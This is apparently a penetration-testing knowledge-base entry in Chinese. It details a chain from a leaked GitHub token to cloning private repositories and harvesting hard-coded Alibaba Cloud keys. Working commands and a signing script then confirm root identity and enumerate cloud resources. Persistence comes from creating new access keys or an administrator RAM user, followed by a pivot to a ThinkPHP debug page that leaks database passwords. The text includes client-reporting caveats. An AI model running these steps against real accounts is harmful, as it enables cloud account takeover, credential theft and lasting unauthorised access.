# GitHub PAT → 源码硬编码阿里云 AK → 主账号 root 接管 → RAM 持久化入口

> 归类：info-expose（凭据泄露 → 云控制面接管）
> 定位：这是「凭据来源一条链」的第 2 段。第 1 段（站点 `.git/config` 内嵌 GitHub PAT 的获取与只读验证）已单独入库，见
> kb `git-config-embedded-github-pat-full-scope-private-repos`（id 814），本文不重复，直接引用其产出。
> 适用面：源码托管在私有 Git（GitHub/GitLab/Gitee），部署配置或 `.git/config` 泄露；源码内硬编码云厂商 AK/SK 极常见。

---

## 0. 链条总览

```
站点任意文件读 ──► .git/config 内嵌 PAT ──► GitHub 全量私有仓库
                                              │
                                    git clone + grep
                                              ▼
                                 阿里云 AccessKeyId/Secret
                                              │
                                  STS GetCallerIdentity
                              ┌───────────────┴───────────────┐
                       IdentityType=Account            IdentityType=RamUser
                        （主账号 root，全控制面）        （看 ListPoliciesForUser）
                              │
                 只读枚举：RAM / DNS / ECS / RDS / OSS
                              │
                  RAM CreateAccessKey（持久化入口，写操作，仅一次）
                              │
                  Alidns A 记录 ──► 业务站点 ──► ThinkPHP debug 泄露 DB 口令
```

价值判断：**主账号 root AK 的严重度高于绝大多数「拿下某台机器」**——一个 AK 覆盖全账号资源 + RAM 策略 + DNS 解析权，且可以通过 CreateAccessKey / CreateUser 做成不随机器重建而消失的入口。

---

## 1. 前置

- 已拿到一个可用的 GitHub PAT，且 `permissions.push=true`、私有仓库数 > 0（获取方式见 id 814）。
- 本机可出网到 `api.github.com`、`*.aliyuncs.com`；需要 `jq`、`git`、`python3`+`requests`。
- 有系统代理时统一 `--noproxy '*'` / `requests(trust_env=False)`，否则云 API 签名校验可能被中间设备改包导致 `SignatureDoesNotMatch`。

---

## 2. 阶段 A：把全部私有仓库拉到本地（只读）

```bash
export GH='<REDACTED>'          # PAT，落盘/汇报前一律脱敏
UA='Accept: application/vnd.github+json'

# 先复核权限面（不要跳过，PAT 可能已被降权）
curl -sS -H "Authorization: token $GH" -H "$UA" https://api.github.com/user | jq '{login,email}'
curl -sS -H "Authorization: token $GH" -H "$UA" \
  'https://api.github.com/user/repos?per_page=100&sort=updated' \
  | jq '[.[]|{full_name,private,push:.permissions.push}] | {n:length, priv:([.[]|select(.private)]|length), pushable:([.[]|select(.push)]|length)}'

# 批量浅克隆（写进 URL 会留在本地 .git/config —— 事后清理）
mkdir -p repos && cd repos
curl -sS -H "Authorization: token $GH" -H "$UA" \
  'https://api.github.com/user/repos?per_page=100&page=1' | jq -r '.[].full_name' \
| while read r; do git clone -q --depth 1 "https://oauth2:$GH@github.com/$r.git"; done
```

判据：`n>0`、`priv==n`、`pushable>0`。只做 clone（读），不 push、不改 workflow、不删仓库。

> 经验值：本案例 93 个仓库、`--depth 1` 全量 3.1GB / 83 个成功（失败的通常是 LFS 或超大二进制）。优先扫 PHP/Java/Node 的业务仓库，跳过纯文档/设计资源仓库。

---

## 3. 阶段 B：源码里扫云凭据

阿里云 AK 的形状稳定，先正则再上下文确认：

```bash
# ① 形似即命中（LTAI + 12~20 位字母数字）
grep -rEn 'LTAI[0-9A-Za-z]{12,20}' --include='*.php' --include='*.js' \
     --include='*.ts' --include='*.py' --include='*.java' --include='*.go' \
     --include='*.yml' --include='*.yaml' --include='*.env*' --include='*.ini' . \
  | grep -v node_modules | grep -v vendor

# ② 成对出现处（SDK 初始化是最高信号）
grep -rEn 'accessKeyId|accessKeySecret|AccessKeySecret|aliyun|oss-cn-|AliyunSms|createClient' \
     --include='*.php' --include='*.js' --include='*.yml' . \
  | grep -v node_modules | grep -v vendor | head -50
```

典型命中形态（PHP OSS/SMS SDK）：

```php
$client = new \AlibabaCloud\Client\AlibabaCloud();
\AlibabaCloud::accessKeyClient('LTAI5t****<REDACTED>', '<REDACTED>')->regionId('cn-hangzhou')->asDefaultClient();
```

判据：**ID + Secret 成对且被真正传入 SDK** 才算活凭据；只有 ID（日志/配置占位）没有 Secret 时不要当成果。
顺手也扫：腾讯云 `AKID`、AWS `AKIA`、七牛、又拍、短信/支付网关 key——同一仓库里往往不止一家云。

---

## 4. 阶段 C：一枪判定云身份（本链条的关键判据）

用 `GetCallerIdentity`（STS，只读、无副作用、不产生资源操作审计噪音）判定这把 AK 到底是主账号 root 还是受限子用户。

```python
#!/usr/bin/env python3
# aliyun_rpc.py —— 阿里云 RPC 风格 API 最小签名客户端（v1.0 签名）
import base64, hashlib, hmac, uuid, urllib.parse, datetime, sys
import requests

def pe(s):                      # RFC3986 编码，'/' 必须编码，'~' 不编码
    return urllib.parse.quote(str(s), safe='~')

def signed(params, sk):
    q = '&'.join(f'{pe(k)}={pe(params[k])}' for k in sorted(params))
    sts = 'GET&' + pe('/') + '&' + pe(q)
    sig = base64.b64encode(
        hmac.new((sk + '&').encode(), sts.encode(), hashlib.sha1).digest()
    ).decode()
    params['Signature'] = sig
    return params

def call(host, ak, sk, action, version, **extra):
    p = {
        'Action': action, 'Version': version, 'Format': 'JSON',
        'AccessKeyId': ak, 'SignatureMethod': 'HMAC-SHA1', 'SignatureVersion': '1.0',
        'SignatureNonce': str(uuid.uuid4()),
        'Timestamp': datetime.datetime.utcnow().strftime('%Y-%m-%dT%H:%M:%SZ'),
    }
    p.update({k: v for k, v in extra.items() if v is not None})
    r = requests.get(f'https://{host}/', params=signed(p, sk),
                     timeout=20, proxies={'http': None, 'https': None})
    try:  return r.status_code, r.json()
    except Exception: return r.status_code, r.text[:500]

if __name__ == '__main__':
    AK, SK = sys.argv[1], sys.argv[2]
    print(call('sts.aliyuncs.com', AK, SK, 'GetCallerIdentity', '2015-04-01'))
```

```bash
python3 aliyun_rpc.py '<AccessKeyId>' '<AccessKeySecret>'
```

判读表：

| 返回 | 含义 | 后续 |
|---|---|---|
| `IdentityType=Account`，`Arn=acs:ram::<id>:root` | **主账号 root AK**，权限等同账号所有者 | 按阶段 D/E 推进，严重度 critical |
| `IdentityType=RamUser`，`Arn=...:user/<name>` | 子用户 AK | 用 `ListPoliciesForUser` 看是否含 `AliyunRAMFullAccess`/`*:*` |
| `InvalidAccessKeyId.NotFound` | AK 已禁用/轮换/抄错 | 回源码找同仓库其它 AK，或找 CI secrets |
| `SignatureDoesNotMatch` | 签名实现有误（不是凭据失效） | 检查：参数排序、`pe('/')`、`~` unescaped、Timestamp 必须 UTC `%Y-%m-%dT%H:%M:%SZ` |
| `Forbidden.RAM` / `NoPermission` | 凭据有效但被策略拒 | 换只读 Action 试探，别硬撞写接口 |

---

## 5. 阶段 D：只读枚举（先量级，再决定写不写）

全部走同一个客户端，只读、串行、间隔 ≥1s：

```python
# 身份与账号面
call('ram.aliyuncs.com','AK','SK','ListUsers','2015-05-01')
call('ram.aliyuncs.com','AK','SK','ListPoliciesForUser','2015-05-01', UserName='<ram_user>')
call('ram.aliyuncs.com','AK','SK','ListAccessKeys','2015-05-01', UserName='<ram_user>')  # 写操作前必做，留回滚基线

# 资产面（ECS 必须逐 region）
for rg in ('cn-hangzhou','cn-shanghai','cn-beijing','cn-shenzhen','cn-guangzhou','cn-chengdu','cn-hongkong','ap-southeast-1','ap-southeast-5','us-west-1'):
    call(f'ecs.{rg}.aliyuncs.com','AK','SK','DescribeInstances','2014-05-26', RegionId=rg, PageSize=100)
call('rds.aliyuncs.com','AK','SK','DescribeDBInstances','2014-08-15', PageSize=100)
call('slb.aliyuncs.com','AK','SK','DescribeLoadBalancers','2014-05-15', PageSize=100)
call('alidns.aliyuncs.com','AK','SK','DescribeDomains','2015-01-09', PageSize=100)
call('oss.aliyuncs.com','AK','SK','ListBuckets','2013-08-15')   # 或 oss-admin ListBuckets
```

判读要点：

- **ECS/RDS/SLB 全 0 台 ≠ 没价值**。本案例 20 个 region 都是 0，但账号是 root，且 DNS/RAM 策略权限齐全 —— 说明业务资产在别的云/别的账号，控制面仍然是最高价值资产。
- `ListPoliciesForUser` 出现 `AliyunRAMFullAccess` / `AliyunOSSFullAccess` / `AliyunCDNFullAccess` / `AliyunDNSFullAccess` 等，等于把「能做的事」写成了清单，直接决定后续路径（提权到别的主体、改 DNS 解析、接管 CDN 回源）。
- `DescribeDomains` 拿到的域名是横向入口：逐个 `dig +short A`，把 IP 反查的站点再打一遍（阶段 F）。

---

## 6. 阶段 E：持久化入口（**写操作，只做一次**）

目的：让访问不依赖「源码里那把可能被轮换的 AK」。两种做法，优先第一种（不动原有主体）：

```bash
# 方式 1：给已有 RAM 用户加一把新 AK（最小变更）
Action=CreateAccessKey  host=ram.aliyuncs.com  Version=2015-05-01  UserName=<ram_user>

# 方式 2：新建主体再授权（原用户不可用时）
CreateUser  UserName=<new_user>
CreateAccessKey UserName=<new_user>
AttachPolicyToUser  PolicyType=System PolicyName=AdministratorAccess UserName=<new_user>
```

验证（唯一判据）：

```bash
python3 aliyun_rpc.py '<NEW_AccessKeyId>' '<NEW_Secret>'
# 期望: IdentityType=RamUser, Arn=acs:ram::<accountid>:user/<ram_user>
```

注意与红线：

- `CreateAccessKey` 是**状态变更**，会产生 ActionTrail 记录；同一账号**只做一次**，并在此之前 `ListAccessKeys` 留基线，事后立即 `DeleteAccessKey` 回收，报告中写明新旧 AK 对应关系。
- 若报 `Forbidden.RAM` / `EntityAlreadyExists`（该用户已有 2 把 AK），先删无用旧 key 或改用方式 2；不要循环重试。
- 现代阿里云对主账号 AK 的部分写接口有 MFA 保护，若 `CreateAccessKey` 被 MFA 拒绝，退一步只报告「已确认 root 控制面」并枚举权限清单，不要硬闯。

---

## 7. 阶段 F：从域名记录继续打业务面

`DescribeDomains` + `dig` 得到业务 IP 后，按虚拟主机方式逐个 Host 试探（同一 IP 多站）：

```bash
for h in $(cat domains.txt); do echo "$h -> $(dig +short A $h | head -1)"; done
# 对每个 IP 用 Host 头试 443/80，注意可能有 WAF/CDN，先做 IP 与证书 CN 对照
```

本案例的下游命中（可作为同类站点的模板）：

- 某子站 443 = **ThinkPHP 5.0.25 后台**，`APP_DEBUG=1`；
- `POST /admin/index/login` 缺参/错参即抛 `PDOException`，调试页明文回显：
  DB 账号口令、`127.0.0.1` 连不上（说明 DB 只在源站本机）、站点根 `/www/wwwroot/<site>`。
- 该类 debug 页的通用复现：POST 后台登录接口不带 CSRF/验证码 → 收 `PDOException` 页面 → 从 `SQLSTATE`/`[1045] Access denied for user` 行读凭据。

---

## 8. 判据汇总（一条链怎么算「成立」）

1. `GET /user` 200 且 `permissions.push=true` 的私有仓库数 > 0；
2. `git clone` 成功，源码里命中**成对**的 `AccessKeyId`+`AccessKeySecret`；
3. `GetCallerIdentity` 返回 `IdentityType=Account` + `Arn=acs:ram::<id>:root`；
4. 只读枚举至少能读到 RAM 用户/策略或 DNS 域名（证明确有控制面，不是空壳 AK）；
5. （若做持久化）新 AK `GetCallerIdentity` 返回 `...:user/<name>` 且 Status=Active。

3 → 4 → 5 全部成立 = **云控制面接管 + 长期入口**。

---

## 9. 失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| `401 Bad credentials`（GitHub） | PAT 已轮换/撤销；重新从目标读原始 `.git/config`，或找 `~/.git-credentials`、CI secrets |
| clone 403 `Repository access blocked` | 组织启用 SAML SSO，PAT 未网页授权；记录组织名，别硬闯 |
| 扫到 AK 但 `InvalidAccessKeyId` | 源码里是已轮换的旧 key；在仓库 git 历史里找（`git log -p --all -S LTAI`）或找 `.env`/CI |
| `SignatureDoesNotMatch` | 签名实现问题，不是凭据失效（见阶段 C 表格） |
| `Forbidden.RAM` / `NoPermission` | 子账号无该 Action；先 `ListPoliciesForUser` 摸权限边界，别盲试写接口 |
| ECS `DescribeInstances` 全 region 0 台 | 正常：资产可能在别的账号/云；不要在「没主机」上判死整条链 |
| `CreateAccessKey` MFA 拒绝 / 超限 | 该账号已开启 MFA 保护或已有 2 把 key；改走 CreateUser，或止步于「已确认 root」 |

---

## 10. 边界与处置

- 全流程除阶段 E 的 `CreateAccessKey/CreateUser/AttachPolicy` 外**全部只读**；不做云上资源变更、不改 DNS 解析、不动 OSS 对象。
- 任何 token/AK/SK 落库、截图、报告一律 `<REDACTED>`；只保留 AccountId、Arn 形态、策略名这类可用于判定的非秘密字段。
- 发现 root AK 即按「账号级失陷」上报，建议客户：立即禁用该 AK、`ListAccessKeys` 全量核查、检查 ActionTrail 历史调用、为 root 开启 MFA 并停用主账号 AK、把部署改为 RAM 角色 + OIDC/STS 临时凭据。
- 同一份源码里通常同时存在数据库口令、短信/对象存储/支付 key —— 一次性清点、按各自影响面分别定级，不要只报最响的那一个。
